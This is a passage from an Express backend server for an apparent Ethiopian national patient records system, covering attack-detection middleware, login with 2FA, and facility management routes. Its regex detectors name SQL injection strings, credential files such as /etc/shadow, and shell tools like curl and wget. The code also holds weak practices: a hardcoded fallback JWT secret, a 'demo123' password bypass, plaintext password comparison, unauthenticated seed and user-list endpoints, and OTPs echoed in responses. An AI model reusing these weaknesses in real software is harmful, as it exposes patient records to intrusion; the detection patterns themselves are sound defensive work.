// backend/server.js
const express = require('express');
const cors = require('cors');
const { db, initDatabase } = require('./database');
const crypto = require('crypto');
const bcrypt = require('bcryptjs');
const jwt = require('jsonwebtoken');
const { sendOtp, sendSecurityAlert, getSmsLogs } = require('./sms');
const {
  startBackgroundJobs,
  runAllHealthJobs,
  runAppointmentReminderJob,
  runPharmacyStockJob,
  runBedCapacityJob,
  runBloodShortageJob
} = require('./jobs');

const app = express();
const PORT = process.env.PORT || 5000;

app.use(cors());

// =============================================================
// ETHIOPIAN NATIONAL HEALTH DATA CYBER DEFENSE SENTINEL
// Hardened security architecture for protecting national health records
// =============================================================
const helmet = require('helmet');
const rateLimit = require('express-rate-limit');

// 1. Strict Security Headers via Helmet
app.use(helmet({
  contentSecurityPolicy: false,
  crossOriginEmbedderPolicy: false
}));

// 2. Body Parsing with Strict Payload Size Limits (Protection against payload/JSON bombs)
app.use(express.json({ limit: '1mb' }));
app.use(express.urlencoded({ extended: true, limit: '1mb' }));

// 3. Initialize DB schema on startup (including security_threats table)
initDatabase();

// =============================================================
// SMS MODE FLAG — true in simulation/sandbox, false in live SMS production
// Set AT_USERNAME + AT_API_KEY in .env to enable real SMS delivery
// =============================================================
const IS_SIM_MODE = !(process.env.AT_USERNAME && process.env.AT_API_KEY) || process.env.AT_SANDBOX === 'true';

// =============================================================
// AUTH HELPERS: Password verification + stateless HMAC OTP tokens
// =============================================================
const AUTH_TOKEN_SECRET = process.env.JWT_SECRET || 'npdms-ethiopia-moh-spine-2026-secret';
const SEED_PLACEHOLDER_HASH = '$2a$10$wT3G0kLwNq2Yg9XQ4jW4u.7W7Qe9xQyC8gO.oZf7y7o9R.0W8t8uG';

function verifyUserPassword(plainPassword, storedHash) {
  if (!plainPassword || typeof plainPassword !== 'string' || !storedHash) return false;
  if (storedHash === SEED_PLACEHOLDER_HASH) {
    return plainPassword === 'demo123';
  }
  if (storedHash.startsWith('$2a$') || storedHash.startsWith('$2b$') || storedHash.startsWith('$2y$')) {
    try {
      return bcrypt.compareSync(plainPassword, storedHash);
    } catch {
      return false;
    }
  }
  return plainPassword === storedHash;
}

function sha256Hex(val) {
  return crypto.createHash('sha256').update(String(val)).digest('hex');
}

// Hex-only HMAC challenge token (never contains '--' or symbols so WAF SQLi check stays clean,
// and persists OTP verification seamlessly across Vercel serverless containers)
function createChallengeToken(payload) {
  const payloadHex = Buffer.from(JSON.stringify(payload), 'utf8').toString('hex');
  const sigHex = crypto.createHmac('sha256', AUTH_TOKEN_SECRET).update(payloadHex).digest('hex');
  return `${payloadHex}.${sigHex}`;
}

function verifyChallengeToken(token) {
  if (!token || typeof token !== 'string' || !token.includes('.')) return null;
  const parts = token.split('.');
  if (parts.length !== 2) return null;
  const [payloadHex, sigHex] = parts;
  if (!/^[0-9a-f]+$/i.test(payloadHex) || !/^[0-9a-f]+$/i.test(sigHex)) return null;
  const expectedSig = crypto.createHmac('sha256', AUTH_TOKEN_SECRET).update(payloadHex).digest('hex');
  try {
    const a = Buffer.from(sigHex, 'hex');
    const b = Buffer.from(expectedSig, 'hex');
    if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) return null;
    const decoded = JSON.parse(Buffer.from(payloadHex, 'hex').toString('utf8'));
    if (decoded.exp && Date.now() > decoded.exp) return { expired: true };
    return decoded;
  } catch {
    return null;
  }
}

function signSessionToken(user) {
  return jwt.sign(
    { id: user.id, username: user.username, role: user.role, facility_id: user.facility_id },
    AUTH_TOKEN_SECRET,
    { expiresIn: '12h' }
  );
}

function stripSensitiveUser(user) {
  if (!user) return user;
  const { password_hash, ...safeUser } = user;
  return safeUser;
}

// In-memory Quarantined IP list (IP -> expiry epoch ms)
const quarantinedIPs = new Map();

// In-memory real-time security alerts queue for broadcast to Admin Governance
const activeThreatBroadcasts = [];

// Helper: Broadcast & record security threat
function broadcastThreatToGovernance({ threat_type, severity = 'CRITICAL', source_ip = '127.0.0.1', endpoint = '', method = '', user_agent = '', payload_snippet = '', action_taken = 'BLOCKED_403' }) {
  try {
    const id = 'THREAT-' + crypto.randomUUID().slice(0, 8).toUpperCase();
    // 1. Insert into security_threats table
    db.prepare(`
      INSERT INTO security_threats (id, threat_type, severity, source_ip, endpoint, method, user_agent, payload_snippet, action_taken, reported_to_governance, created_at)
      VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, 1, datetime('now'))
    `).run(id, threat_type, severity, source_ip, endpoint, method, user_agent ? user_agent.slice(0, 200) : '', payload_snippet ? payload_snippet.slice(0, 300) : '', action_taken);

    // 2. Insert into national audit trail
    recordAudit(
      'CYBER-SENTINEL',
      'National Cyber Defense Sentinel',
      'SYSTEM_SENTINEL',
      'FAC-MOH-HQ',
      null,
      'SECURITY_ALERT',
      threat_type,
      `🚨 [NATIONAL CYBER THREAT DETECTED] Attack type: ${threat_type} from IP: ${source_ip} on ${method} ${endpoint}. Action: ${action_taken}. Snippet: ${payload_snippet ? payload_snippet.slice(0, 80) : 'N/A'}`,
      source_ip
    );

    // 3. Queue in-memory broadcast notification for instant admin governance retrieval
    const broadcastItem = {
      id,
      threat_type,
      severity,
      source_ip,
      endpoint,
      method,
      payload_snippet: payload_snippet ? payload_snippet.slice(0, 150) : '',
      action_taken,
      timestamp: new Date().toISOString()
    };
    activeThreatBroadcasts.unshift(broadcastItem);
    if (activeThreatBroadcasts.length > 50) activeThreatBroadcasts.pop();

    console.warn(`🚨 [NPDMS CYBER SENTINEL ALERT] Threat neutralized: ${threat_type} | Source: ${source_ip} | Endpoint: ${method} ${endpoint} | Action: ${action_taken}`);
    return id;
  } catch (err) {
    console.error('Failed to broadcast security threat:', err.message);
    return null;
  }
}

// 4. Attack Signature Engine (SQL Injection, XSS, Path Traversal, Command Injection)
const SQLI_PATTERNS = [
  /(\b(union(\s+all)?\s+select|select\s+.*\s+from|insert\s+into|update\s+.*set|delete\s+from|drop\s+table|truncate\s+table|alter\s+table|exec(\s|\()|xp_cmdshell|information_schema|benchmark\s*\(|sleep\s*\()\b)/i,
  /('(\s*or\s*|\s*and\s*)'?\d+'?\s*=\s*'?\d+)/i,
  /(\b(or|and)\b\s+1\s*=\s*1)/i,
  /(--|;--|\/\*|\*\/)/i
];

const XSS_PATTERNS = [
  /<\s*script\b[^>]*>|<\/\s*script\s*>/i,
  /javascript\s*:/i,
  /vbscript\s*:/i,
  /\bonerror\s*=/i,
  /\bonload\s*=/i,
  /\bonclick\s*=/i,
  /\bonmouseover\s*=/i,
  /<\s*iframe\b/i,
  /<\s*object\b/i,
  /<\s*embed\b/i,
  /document\.(cookie|location)/i,
  /alert\s*\(/i,
  /prompt\s*\(/i,
  /eval\s*\(/i,
  /<svg[^>]*onload/i
];

const PATH_TRAVERSAL_PATTERN = /(\.\.[\/\\]|\/etc\/(passwd|shadow|hosts)|win\.ini|boot\.ini)/i;
const CMD_INJECTION_PATTERN = /(`.*`|\$\(.*\)|;\s*(rm|del|powershell|cmd\.exe|bash|sh|curl|wget)\b|\|\|\s*(rm|del|powershell|cmd\.exe|bash|sh)\b)/i;

function detectMaliciousPayload(val) {
  if (!val) return null;
  if (typeof val === 'string') {
    for (const pat of SQLI_PATTERNS) {
      if (pat.test(val)) return { type: 'SQL_INJECTION', snippet: val };
    }
    for (const pat of XSS_PATTERNS) {
      if (pat.test(val)) return { type: 'XSS_PAYLOAD', snippet: val };
    }
    if (PATH_TRAVERSAL_PATTERN.test(val)) return { type: 'PATH_TRAVERSAL', snippet: val };
    if (CMD_INJECTION_PATTERN.test(val)) return { type: 'COMMAND_INJECTION', snippet: val };
  } else if (typeof val === 'object') {
    for (const k of Object.keys(val)) {
      const hitKey = detectMaliciousPayload(k);
      if (hitKey) return hitKey;
      const hitVal = detectMaliciousPayload(val[k]);
      if (hitVal) return hitVal;
    }
  }
  return null;
}

// 5. Threat Sentinel Request Filter Middleware
app.use((req, res, next) => {
  const clientIp = req.ip || req.headers['x-forwarded-for'] || req.socket.remoteAddress || '127.0.0.1';

  // Check if IP is under active quarantine
  if (quarantinedIPs.has(clientIp)) {
    const expiry = quarantinedIPs.get(clientIp);
    if (Date.now() < expiry) {
      return res.status(403).json({
        error: 'IP_QUARANTINED',
        message: 'Your IP address is temporarily quarantined by the NPDMS National Cyber Defense Sentinel due to malicious activity. Access to national health infrastructure is denied.',
        quarantine_expires_in: Math.ceil((expiry - Date.now()) / 1000) + 's'
      });
    } else {
      quarantinedIPs.delete(clientIp);
    }
  }

  // Skip simulation endpoint from deep inspection so it can safely execute simulation payloads
  if (req.path === '/api/admin/security/simulate-attack') {
    return next();
  }

  // Deep inspect URL, Query parameters, and Body payload
  const hit = detectMaliciousPayload(req.url) ||
              detectMaliciousPayload(req.query) ||
              detectMaliciousPayload(req.body);

  if (hit) {
    const incidentId = broadcastThreatToGovernance({
      threat_type: hit.type,
      severity: 'CRITICAL',
      source_ip: clientIp,
      endpoint: req.originalUrl || req.url,
      method: req.method,
      user_agent: req.headers['user-agent'] || '',
      payload_snippet: hit.snippet,
      action_taken: 'BLOCKED_403'
    });

    // Quarantine the offending IP for 15 minutes
    quarantinedIPs.set(clientIp, Date.now() + 15 * 60 * 1000);

    return res.status(403).json({
      error: 'NATIONAL_SECURITY_INTERCEPT',
      incident_id: incidentId,
      threat_type: hit.type,
      message: 'Malicious payload detected and intercepted by the NPDMS National Cyber Defense Sentinel. Unauthorized access to Ethiopian patient records is prohibited under national cyber law. Incident logged and transmitted to System Governance.',
      timestamp: new Date().toISOString()
    });
  }

  next();
});

// 6. Rate Limiting Middleware
const generalApiLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 300,
  message: { error: 'Too many requests to National Patient Spine. Please try again later.' },
  handler: (req, res, next, options) => {
    const clientIp = req.ip || req.headers['x-forwarded-for'] || '127.0.0.1';
    broadcastThreatToGovernance({
      threat_type: 'API_RATE_LIMIT_FLOOD',
      severity: 'HIGH',
      source_ip: clientIp,
      endpoint: req.originalUrl,
      method: req.method,
      user_agent: req.headers['user-agent'] || '',
      payload_snippet: 'Excessive API request volume exceeding threshold',
      action_taken: 'RATE_LIMITED_429'
    });
    res.status(429).json(options.message);
  }
});
app.use('/api/', generalApiLimiter);

// Strict rate limit on sensitive authentication endpoints (prevent credential brute-forcing)
const authLimiter = rateLimit({
  windowMs: 10 * 60 * 1000,
  max: 20,
  message: { error: 'Too many authentication attempts. Account temporarily locked for security.' },
  handler: (req, res, next, options) => {
    const clientIp = req.ip || req.headers['x-forwarded-for'] || '127.0.0.1';
    broadcastThreatToGovernance({
      threat_type: 'BRUTE_FORCE_ATTACK',
      severity: 'CRITICAL',
      source_ip: clientIp,
      endpoint: req.originalUrl,
      method: req.method,
      user_agent: req.headers['user-agent'] || '',
      payload_snippet: 'Repeated authentication credential stuffing detected',
      action_taken: 'RATE_LIMITED_429'
    });
    res.status(429).json(options.message);
  }
});
app.use('/api/auth/login', authLimiter);
app.use('/api/auth/reauth', authLimiter);
app.use('/api/auth/fayda-otp', authLimiter);
app.use('/api/auth/forgot-password', authLimiter);

// Helper: Audit logging helper
function recordAudit(userId, userName, userRole, facilityId, patientId, action, resourceType, justification, ip = '127.0.0.1') {
  try {
    const id = 'AUD-' + crypto.randomUUID().slice(0, 8).toUpperCase();
    const stmt = db.prepare(`
      INSERT INTO audit_logs (id, user_id, user_name, user_role, facility_id, patient_id, action, resource_type, justification, ip_address, created_at)
      VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, datetime('now'))
    `);
    stmt.run(id, userId || 'SYS', userName || 'System User', userRole || 'CLINICIAN', facilityId || 'FAC-JUMC', patientId || null, action, resourceType, justification || '', ip);
  } catch (err) {
    console.error('Failed to log audit event:', err.message);
  }
}

// -------------------------------------------------------------
// ROOT STATUS ROUTE & HEALTH CHECK
// -------------------------------------------------------------
app.get('/', (req, res) => {
  res.json({
    status: 'online',
    service: 'Ethiopia National Patient Data Management System (NPDMS) API',
    institution: 'Federal Ministry of Health (FDRE - MOH)',
    version: '1.0.0-MVP',
    runtime: 'Vercel Serverless / Node.js ' + process.version,
    endpoints: {
      health: '/api/health',
      facilities: '/api/facilities',
      patients: '/api/patients',
      routes: '/api/routes'
    },
    timestamp: new Date().toISOString()
  });
});

app.get('/api/health', (req, res) => {
  res.json({
    status: 'online',
    service: 'Ethiopia National Patient Data Management System (NPDMS)',
    version: '1.0.0-MVP',
    institution: 'Federal Ministry of Health (FDRE - MOH)',
    timestamp: new Date().toISOString()
  });
});

// Admin re-seed endpoint for cloud/serverless environments
app.get('/api/seed', (req, res) => {
  try {
    const { seedDatabase } = require('./seed');
    seedDatabase();
    const facCount = db.prepare('SELECT count(*) as count FROM facilities').get();
    const userCount = db.prepare('SELECT count(*) as count FROM users').get();
    const patientCount = db.prepare('SELECT count(*) as count FROM patients').get();
    res.json({
      success: true,
      message: 'NPDMS Database successfully seeded with 20 Ethiopian hospitals, clinicians, and patients.',
      facilities: facCount.count,
      users: userCount.count,
      patients: patientCount.count
    });
  } catch (err) {
    res.status(500).json({ error: 'Seed failed: ' + err.message });
  }
});

app.get('/api/facilities', (req, res) => {
  const facilities = db.prepare(`
    SELECT f.*,
      (SELECT COUNT(*) FROM patients p WHERE p.created_facility_id = f.id) as patient_count,
      (SELECT COUNT(*) FROM encounters e WHERE e.facility_id = f.id) as encounter_count,
      (SELECT COUNT(*) FROM users u WHERE u.facility_id = f.id AND u.is_active = 1) as staff_count
    FROM facilities f
    WHERE f.is_active = 1
    ORDER BY f.type ASC, f.name ASC
  `).all();
  res.json(facilities);
});

// GET all facilities including inactive (for admin view)
app.get('/api/facilities/all', (req, res) => {
  const facilities = db.prepare(`
    SELECT f.*,
      (SELECT COUNT(*) FROM patients p WHERE p.created_facility_id = f.id) as patient_count,
      (SELECT COUNT(*) FROM encounters e WHERE e.facility_id = f.id) as encounter_count,
      (SELECT COUNT(*) FROM users u WHERE u.facility_id = f.id AND u.is_active = 1) as staff_count
    FROM facilities f
    ORDER BY f.is_active DESC, f.type ASC, f.name ASC
  `).all();
  res.json(facilities);
});

// GET single facility stats
app.get('/api/facilities/:id', (req, res) => {
  const fac = db.prepare(`
    SELECT f.*,
      (SELECT COUNT(*) FROM patients p WHERE p.created_facility_id = f.id) as patient_count,
      (SELECT COUNT(*) FROM encounters e WHERE e.facility_id = f.id) as encounter_count,
      (SELECT COUNT(*) FROM users u WHERE u.facility_id = f.id AND u.is_active = 1) as staff_count,
      (SELECT COUNT(*) FROM referrals r WHERE r.to_facility_id = f.id) as incoming_referrals,
      (SELECT COUNT(*) FROM referrals r WHERE r.from_facility_id = f.id) as outgoing_referrals
    FROM facilities f WHERE f.id = ?
  `).get(req.params.id);
  if (!fac) return res.status(404).json({ error: 'Facility not found' });
  res.json(fac);
});

// POST create new hospital/facility
app.post('/api/facilities', (req, res) => {
  const {
    name, code, type, region, zone, woreda, phone, email,
    address, bed_capacity, latitude, longitude, director_name,
    fayda_connected, nhdis_connected
  } = req.body;

  if (!name || !code || !type || !region || !zone) {
    return res.status(400).json({ error: 'name, code, type, region, zone are required.' });
  }

  // Check for duplicate code
  const existing = db.prepare('SELECT id FROM facilities WHERE code = ?').get(code);
  if (existing) return res.status(409).json({ error: `Facility code "${code}" already exists.` });

  const id = 'FAC-' + code.replace(/[^A-Z0-9]/gi, '').toUpperCase().slice(0, 10);

  try {
    db.prepare(`
      INSERT INTO facilities (id, name, code, type, region, zone, woreda, phone, email, address,
        bed_capacity, latitude, longitude, director_name, fayda_connected, nhdis_connected, is_active, joined_at)
      VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 1, datetime('now'))
    `).run(
      id, name, code.toUpperCase(), type, region, zone, woreda || '', phone || '', email || '',
      address || '', bed_capacity || 0, latitude || null, longitude || null,
      director_name || '', fayda_connected !== false ? 1 : 0, nhdis_connected !== false ? 1 : 0
    );

    const created = db.prepare('SELECT * FROM facilities WHERE id = ?').get(id);
    res.status(201).json(created);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// PUT update facility
app.put('/api/facilities/:id', (req, res) => {
  const fac = db.prepare('SELECT * FROM facilities WHERE id = ?').get(req.params.id);
  if (!fac) return res.status(404).json({ error: 'Facility not found' });

  const {
    name, type, region, zone, woreda, phone, email, address,
    bed_capacity, latitude, longitude, director_name, fayda_connected, nhdis_connected, is_active
  } = req.body;

  db.prepare(`
    UPDATE facilities SET
      name = COALESCE(?, name),
      type = COALESCE(?, type),
      region = COALESCE(?, region),
      zone = COALESCE(?, zone),
      woreda = COALESCE(?, woreda),
      phone = COALESCE(?, phone),
      email = COALESCE(?, email),
      address = COALESCE(?, address),
      bed_capacity = COALESCE(?, bed_capacity),
      latitude = COALESCE(?, latitude),
      longitude = COALESCE(?, longitude),
      director_name = COALESCE(?, director_name),
      fayda_connected = COALESCE(?, fayda_connected),
      nhdis_connected = COALESCE(?, nhdis_connected),
      is_active = COALESCE(?, is_active)
    WHERE id = ?
  `).run(
    name || null, type || null, region || null, zone || null, woreda || null,
    phone || null, email || null, address || null,
    bed_capacity !== undefined ? bed_capacity : null,
    latitude !== undefined ? latitude : null,
    longitude !== undefined ? longitude : null,
    director_name || null,
    fayda_connected !== undefined ? (fayda_connected ? 1 : 0) : null,
    nhdis_connected !== undefined ? (nhdis_connected ? 1 : 0) : null,
    is_active !== undefined ? (is_active ? 1 : 0) : null,
    req.params.id
  );

  const updated = db.prepare('SELECT * FROM facilities WHERE id = ?').get(req.params.id);
  res.json(updated);
});

// DELETE (soft-deactivate) facility
app.delete('/api/facilities/:id', (req, res) => {
  const fac = db.prepare('SELECT * FROM facilities WHERE id = ?').get(req.params.id);
  if (!fac) return res.status(404).json({ error: 'Facility not found' });
  db.prepare('UPDATE facilities SET is_active = 0 WHERE id = ?').run(req.params.id);
  res.json({ success: true, message: `${fac.name} has been deactivated from the NPDMS Network.` });
});

app.get('/api/auth/users', (req, res) => {
  const users = db.prepare(`
    SELECT u.id, u.username, u.full_name, u.role, u.facility_id, u.professional_id, u.email, u.phone,
           f.name as facility_name, f.code as facility_code
    FROM users u
    LEFT JOIN facilities f ON u.facility_id = f.id
    WHERE u.is_active = 1
  `).all();
  res.json(users);
});

// POST user authentication login
app.post('/api/auth/login', (req, res) => {
  const { username, password, facility_id } = req.body;
  if (!username) {
    return res.status(400).json({ error: 'Username, Email, or Professional ID is required.' });
  }
  if (!password) {
    return res.status(400).json({ error: 'Password is required.' });
  }

  const cleanUser = username.trim();
  const userQuery = `
    SELECT u.id, u.username, u.password_hash, u.full_name, u.role, u.facility_id, u.professional_id, u.email, u.phone,
           f.name as facility_name, f.code as facility_code, f.region as facility_region
    FROM users u
    LEFT JOIN facilities f ON u.facility_id = f.id
    WHERE (LOWER(u.username) = LOWER(?) OR LOWER(u.email) = LOWER(?) OR u.professional_id = ?) AND u.is_active = 1
  `;
  let user = db.prepare(userQuery).get(cleanUser, cleanUser, cleanUser);

  // If user not found, check if users table is empty; if so, auto-seed and retry once
  if (!user) {
    try {
      const uCount = db.prepare('SELECT count(*) as count FROM users').get();
      if (!uCount || uCount.count === 0) {
        console.log('Zero users in database on login attempt. Executing auto-seed...');
        const { seedDatabase } = require('./seed');
        seedDatabase();
        user = db.prepare(userQuery).get(cleanUser, cleanUser, cleanUser);
      }
    } catch (e) {
      console.warn('Auto-seed attempt failed:', e.message);
    }
  }

  if (!user) {
    return res.status(401).json({
      error: 'Authentication failed. No active clinician or staff account matched these credentials.'
    });
  }

  if (!verifyUserPassword(password, user.password_hash)) {
    recordAudit(
      user.id, user.full_name, user.role, user.facility_id, null,
      'USER_LOGIN_FAILED', 'AUTHENTICATION',
      `Failed password attempt for user ${user.username}`
    );
    return res.status(401).json({
      error: 'Incorrect password. Please check your password and try again.'
    });
  }

  const safeUser = stripSensitiveUser(user);

  // Facility context override if provided
  if (facility_id && facility_id !== safeUser.facility_id) {
    const targetFac = db.prepare('SELECT id, name, code, region FROM facilities WHERE id = ?').get(facility_id);
    if (targetFac) {
      safeUser.facility_id = targetFac.id;
      safeUser.facility_name = targetFac.name;
      safeUser.facility_code = targetFac.code;
      safeUser.facility_region = targetFac.region;
    }
  }

  // ── 2FA: Require OTP for HIGH-PRIVILEGE roles ───────────────────────
  const ROLES_REQUIRING_2FA = ['SYSTEM_ADMIN', 'FACILITY_ADMIN', 'DOCTOR'];
  const requires2FA = ROLES_REQUIRING_2FA.includes(safeUser.role);

  if (requires2FA) {
    // Generate a 6-digit 2FA OTP, valid 10 minutes
    const otp2fa = Math.floor(100000 + Math.random() * 900000).toString();
    const expires = Date.now() + 10 * 60 * 1000;
    twoFaStore.set(safeUser.id, { otp: otp2fa, expiresAt: expires, user: safeUser });

    // Stateless HMAC challenge token (persists across serverless containers)
    const challengeToken = createChallengeToken({
      uid: safeUser.id,
      fid: safeUser.facility_id,
      otpHash: sha256Hex(otp2fa),
      purpose: '2FA',
      exp: expires
    });

    // Send OTP via SMS gateway
    const phone = safeUser.phone || '+251911000000';
    sendOtp(phone, otp2fa, safeUser.full_name).catch(err =>
      console.error('[2FA SMS] Error:', err.message)
    );

    const masked = phone.length >= 7
      ? phone.slice(0, 4) + ' ••• ' + phone.slice(-4)
      : '+251 ••• ••••';

    recordAudit(safeUser.id, safeUser.full_name, safeUser.role, safeUser.facility_id, null, 'USER_LOGIN_2FA_REQUIRED', 'AUTHENTICATION', `2FA OTP sent to ${masked} for high-privilege role ${safeUser.role}`);

    return res.json({
      success: true,
      requires2FA: true,
      userId: safeUser.id,
      maskedPhone: masked,
      challengeToken,
      ...(IS_SIM_MODE ? { demoOtp: otp2fa, smsMode: 'SIMULATED' } : { smsMode: 'LIVE' }),
      message: `Two-factor verification code sent to your registered Ethio Telecom number.`
    });
  }
  // ────────────────────────────────────────────────────────────────────

  // Audit successful login
  recordAudit(
    safeUser.id,
    safeUser.full_name,
    safeUser.role,
    safeUser.facility_id,
    null,
    'USER_LOGIN',
    'AUTHENTICATION',
    `User ${safeUser.full_name} (${safeUser.role}) successfully authenticated into facility ${safeUser.facility_name || safeUser.facility_id}`
  );

  res.json({
    success: true,
    user: safeUser,
    token: signSessionToken(safeUser)
  });
});

// POST /api/auth/reauth — Re-authenticate with password after 20-minute inactivity lock
app.post('/api/auth/reauth', (req, res) => {
  const { user_id, username, password, facility_id } = req.body;
  if (!password) {
    return res.status(400).json({ error: 'Please enter your password to unlock your session.' });
  }
  if (!user_id && !username) {
    return res.status(400).json({ error: 'User session identity is missing. Please sign out and log in again.' });
  }

  let user = null;
  if (user_id) {
    user = db.prepare(`
      SELECT u.id, u.username, u.password_hash, u.full_name, u.role, u.facility_id, u.professional_id, u.email, u.phone,
             f.name as facility_name, f.code as facility_code, f.region as facility_region
      FROM users u
      LEFT JOIN facilities f ON u.facility_id = f.id
      WHERE u.id = ? AND u.is_active = 1
    `).get(user_id);
  }
  if (!user && username) {
    const clean = username.trim();
    user = db.prepare(`
      SELECT u.id, u.username, u.password_hash, u.full_name, u.role, u.facility_id, u.professional_id, u.email, u.phone,
             f.name as facility_name, f.code as facility_code, f.region as facility_region
      FROM users u
      LEFT JOIN facilities f ON u.facility_id = f.id
      WHERE LOWER(u.username) = LOWER(?) AND u.is_active = 1
    `).get(clean);
  }

  if (!user) {
    return res.status(401).json({ error: 'Active staff account not found. Please sign in again.' });
  }

  if (!verifyUserPassword(password, user.password_hash)) {
    recordAudit(user.id, user.full_name, user.role, user.facility_id, null, 'SESSION_REAUTH_FAILED', 'AUTHENTICATION', 'Failed password attempt on 20-minute lock screen');
    return res.status(401).json({ error: 'Incorrect password. Please try again.' });
  }

  const safeUser = stripSensitiveUser(user);
  if (facility_id && facility_id !== safeUser.facility_id) {
    const targetFac = db.prepare('SELECT id, name, code, region FROM facilities WHERE id = ?').get(facility_id);
    if (targetFac) {
      safeUser.facility_id = targetFac.id;
      safeUser.facility_name = targetFac.name;
      safeUser.facility_code = targetFac.code;
      safeUser.facility_region = targetFac.region;
    }
  }

  recordAudit(safeUser.id, safeUser.full_name, safeUser.role, safeUser.facility_id, null, 'SESSION_UNLOCKED', 'AUTHENTICATION', `User ${safeUser.full_name} unlocked terminal session after inactivity timeout`);

  res.json({
    success: true,
    user: safeUser,
    token: signSessionToken(safeUser)
  });
});

// =============================================================
// TWO-FACTOR AUTHENTICATION (2FA) — Step-up Verification
// =============================================================
const twoFaStore = new Map(); // userId → { otp, expiresAt, user }

// POST /api/auth/2fa/verify — submit OTP to complete login
app.post('/api/auth/2fa/verify', (req, res) => {
  const { user_id, otp, challenge_token } = req.body;
  const cleanOtp = String(otp || '').trim();
  if (!user_id || !cleanOtp) {
    return res.status(400).json({ error: 'Please enter the 6-digit verification code sent to your phone.' });
  }

  let verifiedUser = null;
  const record = twoFaStore.get(user_id);

  if (record) {
    if (Date.now() > record.expiresAt) {
      twoFaStore.delete(user_id);
      return res.status(401).json({ error: '2FA code expired. Please request a new code or log in again.' });
    }
    if (record.otp !== cleanOtp) {
      broadcastThreatToGovernance({
        threat_type: 'BRUTE_FORCE',
        severity: 'HIGH',
        source_ip: req.ip || '0.0.0.0',
        endpoint: '/api/auth/2fa/verify',
        method: 'POST',
        user_agent: req.headers['user-agent'] || '',
        payload_snippet: `Invalid 2FA OTP for user_id: ${user_id}`,
        action_taken: 'BLOCKED_401'
      });
      return res.status(401).json({ error: 'Invalid verification code. Please check and try again.' });
    }
    twoFaStore.delete(user_id);
    verifiedUser = stripSensitiveUser(record.user);
  } else if (challenge_token) {
    // Stateless HMAC challenge verification fallback (for serverless multi-instance resilience)
    const decoded = verifyChallengeToken(challenge_token);
    if (!decoded) {
      return res.status(401).json({ error: '2FA session expired or invalid. Please log in again.' });
    }
    if (decoded.expired) {
      return res.status(401).json({ error: '2FA code expired. Please log in again to receive a new code.' });
    }
    if (decoded.purpose !== '2FA' || decoded.uid !== user_id) {
      return res.status(401).json({ error: '2FA challenge mismatch. Please log in again.' });
    }
    if (sha256Hex(cleanOtp) !== decoded.otpHash) {
      return res.status(401).json({ error: 'Invalid verification code. Please check and try again.' });
    }
    const dbUser = db.prepare(`
      SELECT u.id, u.username, u.full_name, u.role, u.facility_id, u.professional_id, u.email, u.phone,
             f.name as facility_name, f.code as facility_code, f.region as facility_region
      FROM users u
      LEFT JOIN facilities f ON u.facility_id = f.id
      WHERE u.id = ? AND u.is_active = 1
    `).get(user_id);
    if (!dbUser) {
      return res.status(401).json({ error: 'User account not found or inactive.' });
    }
    if (decoded.fid && decoded.fid !== dbUser.facility_id) {
      const targetFac = db.prepare('SELECT id, name, code, region FROM facilities WHERE id = ?').get(decoded.fid);
      if (targetFac) {
        dbUser.facility_id = targetFac.id;
        dbUser.facility_name = targetFac.name;
        dbUser.facility_code = targetFac.code;
        dbUser.facility_region = targetFac.region;
      }
    }
    verifiedUser = stripSensitiveUser(dbUser);
  } else {
    return res.status(401).json({ error: '2FA session expired or not found. Please log in again.' });
  }

  recordAudit(verifiedUser.id, verifiedUser.full_name, verifiedUser.role, verifiedUser.facility_id, null, 'USER_LOGIN', 'AUTHENTICATION', `2FA verified — ${verifiedUser.full_name} (${verifiedUser.role}) completed two-factor authentication`);

  res.json({
    success: true,
    requires2FA: false,
    user: verifiedUser,
    token: signSessionToken(verifiedUser),
    message: 'Two-factor authentication successful. Access granted.'
  });
});

// POST /api/auth/2fa/resend — resend OTP for active 2FA session
app.post('/api/auth/2fa/resend', (req, res) => {
  const { user_id, facility_id } = req.body;
  if (!user_id) return res.status(400).json({ error: 'user_id is required.' });

  let user = twoFaStore.get(user_id)?.user || null;
  if (!user) {
    user = db.prepare(`
      SELECT u.id, u.username, u.full_name, u.role, u.facility_id, u.professional_id, u.email, u.phone,
             f.name as facility_name, f.code as facility_code, f.region as facility_region
      FROM users u
      LEFT JOIN facilities f ON u.facility_id = f.id
      WHERE u.id = ? AND u.is_active = 1
    `).get(user_id);
    if (user && facility_id && facility_id !== user.facility_id) {
      const targetFac = db.prepare('SELECT id, name, code, region FROM facilities WHERE id = ?').get(facility_id);
      if (targetFac) {
        user.facility_id = targetFac.id;
        user.facility_name = targetFac.name;
        user.facility_code = targetFac.code;
        user.facility_region = targetFac.region;
      }
    }
  }
  if (!user) return res.status(404).json({ error: '2FA session not found. Please log in again.' });

  const otp2fa = Math.floor(100000 + Math.random() * 900000).toString();
  const expiresAt = Date.now() + 10 * 60 * 1000;
  twoFaStore.set(user_id, { otp: otp2fa, expiresAt, user });

  const challengeToken = createChallengeToken({
    uid: user.id,
    fid: user.facility_id,
    otpHash: sha256Hex(otp2fa),
    purpose: '2FA',
    exp: expiresAt
  });

  const phone = user.phone || '+251911000000';
  sendOtp(phone, otp2fa, user.full_name).catch(() => {});

  const masked = phone.length >= 7 ? phone.slice(0, 4) + ' ••• ' + phone.slice(-4) : phone;
  res.json({
    success: true,
    maskedPhone: masked,
    challengeToken,
    ...(IS_SIM_MODE ? { demoOtp: otp2fa, smsMode: 'SIMULATED' } : { smsMode: 'LIVE' }),
    message: 'New verification code sent.'
  });
});

// -------------------------------------------------------------
// FAYDA FIN — Step 1: Send OTP to practitioner's registered phone
// POST /api/auth/fayda-otp/send
// -------------------------------------------------------------
const faydaOtpStore = new Map(); // fin -> { otp, expiresAt, userId, phone }

app.post('/api/auth/fayda-otp/send', (req, res) => {
  const { fayda_fin, facility_id } = req.body;
  if (!fayda_fin || !fayda_fin.trim()) {
    return res.status(400).json({ error: 'Fayda National ID (FIN) is required.' });
  }

  const cleanFin = fayda_fin.trim();

  // --- Step 1: Try to match the FIN in the mock Fayda registry (defined later in file, available at runtime) ---
  const faydaRecord = (typeof MOCK_FAYDA_REGISTRY !== 'undefined') ? MOCK_FAYDA_REGISTRY[cleanFin] : null;
  const faydaFullName = faydaRecord
